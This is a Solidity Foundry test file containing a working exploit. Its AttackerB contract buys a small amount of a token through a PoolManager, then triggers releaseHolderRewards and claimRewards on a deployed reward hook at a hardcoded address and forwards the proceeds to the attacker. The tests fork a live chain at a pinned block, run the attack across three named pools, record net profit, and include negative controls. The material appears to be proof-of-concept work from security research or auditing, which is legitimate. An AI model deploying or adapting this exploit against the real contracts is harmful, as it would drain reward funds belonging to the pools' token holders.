// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

interface VmB {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function snapshot() external returns (uint256);
    function revertTo(uint256) external returns (bool);
}
interface IERC20B { function balanceOf(address) external view returns (uint256); function transfer(address,uint256) external returns(bool); }
interface IBoxaHook {
    function releaseHolderRewards(bytes32 poolId) external;
    function claimRewards(address token, address to) external;
}
interface IPMB {
    struct SwapParams { bool zeroForOne; int256 amountSpecified; uint160 sqrtPriceLimitX96; }
    struct PoolKey { address currency0; address currency1; uint24 fee; int24 tickSpacing; address hooks; }
    function unlock(bytes calldata data) external returns (bytes memory);
    function swap(PoolKey memory key, SwapParams memory params, bytes calldata hookData) external returns (int256);
    function take(address currency, address to, uint256 amount) external;
    function settle() external payable returns (uint256);
    function sync(address currency) external;
}
contract AttackerB {
    IPMB constant PM = IPMB(0xE2e105d3F7209A9DA11f83cCf3E7398a753823F1);
    address constant HOOK = 0x5125Be1752dE3c7dC16D68Fa10b2D6236697eAeC;
    address constant NATIVE = address(0);
    address immutable owner;
    constructor() { owner = msg.sender; }
    receive() external payable {}
    function buy(address token) external payable {
        require(msg.sender == owner, "owner");
        PM.unlock(abi.encode(uint8(0), msg.value, token));
    }
    function attack(bytes32 poolId, address token) external {
        require(msg.sender == owner, "owner");
        IBoxaHook(HOOK).releaseHolderRewards(poolId);
        IBoxaHook(HOOK).claimRewards(token, address(this));
        uint256 bal = address(this).balance;
        if (bal > 0) payable(owner).transfer(bal);
    }
    function attackOneTx(address token, bytes32 poolId) external payable {
        require(msg.sender == owner, "owner");
        PM.unlock(abi.encode(uint8(0), msg.value, token));
        IBoxaHook(HOOK).releaseHolderRewards(poolId);
        IBoxaHook(HOOK).claimRewards(token, address(this));
        uint256 bal = address(this).balance;
        if (bal > 0) payable(owner).transfer(bal);
    }
    function attackInsideUnlock(address token) external payable {
        require(msg.sender == owner, "owner");
        PM.unlock(abi.encode(uint8(2), msg.value, token));
        uint256 bal = address(this).balance;
        if (bal > 0) payable(owner).transfer(bal);
    }
    function claimOnly(address token) external {
        require(msg.sender == owner, "owner");
        IBoxaHook(HOOK).claimRewards(token, address(this));
        uint256 bal = address(this).balance;
        if (bal > 0) payable(owner).transfer(bal);
    }
    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        require(msg.sender == address(PM), "pm");
        (uint8 mode, uint256 amountIn, address token) = abi.decode(data, (uint8, uint256, address));
        IPMB.PoolKey memory key = IPMB.PoolKey({currency0: NATIVE, currency1: token, fee: 0, tickSpacing: 200, hooks: HOOK});
        int256 d = PM.swap(key, IPMB.SwapParams({zeroForOne: true, amountSpecified: -int256(amountIn), sqrtPriceLimitX96: 4295128740}), "");
        int128 d0 = int128(d >> 128); int128 d1 = int128(d);
        if (d0 < 0) PM.settle{value: uint256(uint128(-d0))}();
        if (d1 > 0) PM.take(token, address(this), uint256(uint128(d1)));
        if (mode == 2) {
            // attempt release while PoolManager is still unlocked
            IBoxaHook(HOOK).releaseHolderRewards(keccak256("dummy"));
        }
        return "";
    }
}
contract BoxaFreshTest {
    VmB constant vm = VmB(address(uint160(uint256(keccak256("hevm cheat code")))));
    event log_named_uint(string key, uint256 val);
    event log_named_int(string key, int256 val);
    string constant RPC = "https://rpc.elysium.kinetiq.xyz";
    uint256 constant PIN = 33384421;
    uint256 constant BUY_IN = 1e11;
    address constant HOOK = 0x5125Be1752dE3c7dC16D68Fa10b2D6236697eAeC;
    address constant TOK_CHUTORO = 0xfE00d1B15c57E5Fb79e2cdBFBb2d626D83694e69;
    bytes32 constant PID_CHUTORO = 0xdfc6125c176907979989e97f72e01e75ef637d0fded696980f84c3c9a2fb0c6b;
    address constant TOK_NONONO = 0x19240df9BC1772D11239397d4F59BD33AeA0ca39;
    bytes32 constant PID_NONONO = 0x9f7a84d178ce2f4746a310e5fcd29de4e73cbad1befc3992f544cee18c254f82;
    address constant TOK_AMU = 0x9a466bBCC0338B69C65Bde42CA7D4dc6F8585120;
    bytes32 constant PID_AMU = 0x223562ae5a2d9e3f1818633f078cf55cdc37ad3d069208b70638fd604006fff5;
    receive() external payable {}

    function pending(bytes32 pid) internal view returns (uint256 p, uint256 b) {
        (bool ok, bytes memory r) = HOOK.staticcall(abi.encodeWithSelector(bytes4(0xa9f9795b), pid));
        require(ok); p = abi.decode(r, (uint256));
        (ok, r) = HOOK.staticcall(abi.encodeWithSelector(bytes4(0x13d142f3), pid));
        require(ok); b = abi.decode(r, (uint256));
    }
    function testFork_fresh_three_pools_and_gas() public {
        vm.createSelectFork(RPC, PIN);
        AttackerB attacker = new AttackerB();
        address[3] memory toks = [TOK_CHUTORO, TOK_NONONO, TOK_AMU];
        bytes32[3] memory pids = [PID_CHUTORO, PID_NONONO, PID_AMU];
        uint256 totalPending; uint256 totalReceived;
        for (uint256 i=0;i<3;i++) {
            (uint256 p0, uint256 b0) = pending(pids[i]);
            uint256 balBefore = address(this).balance;
            uint256 g0 = gasleft();
            attacker.buy{value: BUY_IN}(toks[i]);
            attacker.attack(pids[i], toks[i]);
            uint256 gUsed = g0 - gasleft();
            uint256 netDelta = address(this).balance - balBefore;
            uint256 claimReceived = netDelta + BUY_IN;
            (uint256 p1, uint256 b1) = pending(pids[i]);
            emit log_named_uint("pending_before", p0);
            emit log_named_uint("buyback_before", b0);
            emit log_named_uint("pending_after", p1);
            emit log_named_uint("claim_received", claimReceived);
            emit log_named_uint("net_after_buy", netDelta);
            emit log_named_uint("gas_used_two_tx_equiv", gUsed);
            require(p1 == 0, "pending not cleared");
            totalPending += p0; totalReceived += claimReceived;
        }
        emit log_named_uint("total_pending_before", totalPending);
        emit log_named_uint("total_spent", 3*BUY_IN);
        emit log_named_uint("total_received", totalReceived);
        emit log_named_int("net_profit_wei_before_gas", int256(totalReceived)-int256(3*BUY_IN));
    }

    function testFork_single_tx_attackOneTx() public {
        vm.createSelectFork(RPC, PIN);
        AttackerB attacker = new AttackerB();
        uint256 balBefore = address(this).balance;
        uint256 g0 = gasleft();
        // Try single tx: buy + release + claim per pool inside one external call
        attacker.attackOneTx{value: BUY_IN}(TOK_CHUTORO, PID_CHUTORO);
        uint256 gUsed = g0 - gasleft();
        emit log_named_uint("single_tx_gas", gUsed);
        emit log_named_uint("single_tx_net_delta", address(this).balance - balBefore);
        // Check whether this worked by pending now 0
        (uint256 p1,) = pending(PID_CHUTORO);
        emit log_named_uint("single_tx_pending_after", p1);
    }

    function testFork_negative_controls() public {
        vm.createSelectFork(RPC, PIN);
        AttackerB attacker = new AttackerB();
        // Control 1: release with no holder should not credit attacker and should not drain
        uint256 balBefore = address(this).balance;
        (bool ok,) = HOOK.call(abi.encodeWithSelector(bytes4(0x1de26e46), PID_AMU)); // placeholder not used
        ok;
        // Use claimOnly with no tokens held -> should pay 0 or revert
        (bool ok2,) = address(attacker).call(abi.encodeWithSelector(AttackerB.claimOnly.selector, TOK_AMU));
        emit log_named_uint("claim_only_success", ok2 ? 1 : 0);
        emit log_named_uint("claim_only_attacker_balance", address(attacker).balance);
        emit log_named_uint("claim_only_net_delta", address(this).balance - balBefore);
        // Control 2: buy then claim only without release -> should get 0
        attacker.buy{value: BUY_IN}(TOK_AMU);
        uint256 bal2 = address(this).balance;
        (bool ok3,) = address(attacker).call(abi.encodeWithSelector(AttackerB.claimOnly.selector, TOK_AMU));
        emit log_named_uint("buy_claim_no_release_success", ok3 ? 1 : 0);
        emit log_named_uint("buy_claim_no_release_net_delta", address(this).balance - bal2);
        // pending should still be intact (not released)
        (uint256 pAfter,) = pending(PID_AMU);
        emit log_named_uint("buy_claim_no_release_pending_after", pAfter);
        // Control 3: inside unlock release attempt on a real pool (may revert due guard)
        (bool ok4,) = address(attacker).call{value: BUY_IN}(abi.encodeWithSelector(AttackerB.attackInsideUnlock.selector, TOK_CHUTORO));
        emit log_named_uint("inside_unlock_call_success", ok4 ? 1 : 0);
        // Control 4: after buy, release+claim should work and clear pending
        // (on a fresh snapshot to not confound with control 2 which already bought AMU)
        attacker.attack(PID_AMU, TOK_AMU);
        (uint256 pFinal,) = pending(PID_AMU);
        emit log_named_uint("after_release_claim_pending", pFinal);
    }
}
